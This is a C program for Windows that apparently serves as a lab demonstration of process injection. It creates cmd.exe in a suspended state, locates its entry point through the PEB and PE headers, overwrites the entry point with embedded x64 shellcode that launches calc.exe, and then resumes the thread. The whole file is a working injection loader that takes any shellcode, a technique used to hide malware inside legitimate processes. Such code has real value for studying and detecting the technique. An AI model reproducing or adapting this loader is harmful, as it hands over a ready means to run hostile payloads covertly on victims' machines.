#define _WIN32_WINNT 0x0600

#include <windows.h>
#include <winternl.h>
#include <stdio.h>

typedef NTSTATUS (NTAPI *pfnNtQueryInformationProcess)(
                HANDLE ProcessHandle,
                PROCESSINFOCLASS ProcessInformationClass,
                PVOID ProcessInformation,
                ULONG ProcessInformationLength,
                PULONG ReturnLength
                );

// calc shellcode
unsigned char shellcode[] =
"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
"\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
"\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
"\x6f\x87\xff\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd"
"\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
"\xd5\x63\x61\x6c\x63\x2e\x65\x78\x65\x00";

int main() {

        STARTUPINFOA si = { sizeof(si) };
        PROCESS_INFORMATION pi = { 0 };

        // 1. Create suspended process
        CreateProcessA(
                        "C:\\Windows\\System32\\cmd.exe",
                        NULL,
                        NULL,
                        NULL,
                        FALSE,
                        CREATE_SUSPENDED,
                        NULL,
                        NULL,
                        &si,
                        &pi
                      );

        // 2. Get NtQueryInformationProcess
        pfnNtQueryInformationProcess NtQueryInformationProcess =
                (pfnNtQueryInformationProcess)GetProcAddress(
                                GetModuleHandleA("ntdll.dll"),
                                "NtQueryInformationProcess"
                                );

        PROCESS_BASIC_INFORMATION pbi = { 0 };
        ULONG returnLen = 0;

        // 3. Get PEB
        NtQueryInformationProcess(
                        pi.hProcess,
                        ProcessBasicInformation,
                        &pbi,
                        sizeof(pbi),
                        &returnLen
                        );

        // 4. Read ImageBase from PEB (x64 = +0x10)
        LPVOID imageBase = NULL;
        SIZE_T bytesRead = 0;

        ReadProcessMemory(
                        pi.hProcess,
                        (PBYTE)pbi.PebBaseAddress + 0x10,
                        &imageBase,
                        sizeof(LPVOID),
                        &bytesRead
                        );

        // 5. Read DOS header
        IMAGE_DOS_HEADER dos = { 0 };

        ReadProcessMemory(
                        pi.hProcess,
                        imageBase,
                        &dos,
                        sizeof(dos),
                        &bytesRead
                        );

        // 6. Read NT headers
        IMAGE_NT_HEADERS nt = { 0 };

        ReadProcessMemory(
                        pi.hProcess,
                        (PBYTE)imageBase + dos.e_lfanew,
                        &nt,
                        sizeof(nt),
                        &bytesRead
                        );

        // 7. Compute EntryPoint
        LPVOID entryPoint = (PBYTE)imageBase +
                nt.OptionalHeader.AddressOfEntryPoint;

        // 8. Overwrite EntryPoint with shellcode
        WriteProcessMemory(
                        pi.hProcess,
                        entryPoint,
                        shellcode,
                        sizeof(shellcode),
                        NULL
                        );

        printf("[+] cmd.exe created suspended. PID: %lu\n", pi.dwProcessId);
        printf("[*] Check Process Hacker now, then press ENTER to run shellcode...\n");
        getchar();

        // 9. Resume execution
        ResumeThread(pi.hThread);

        return 0;
}
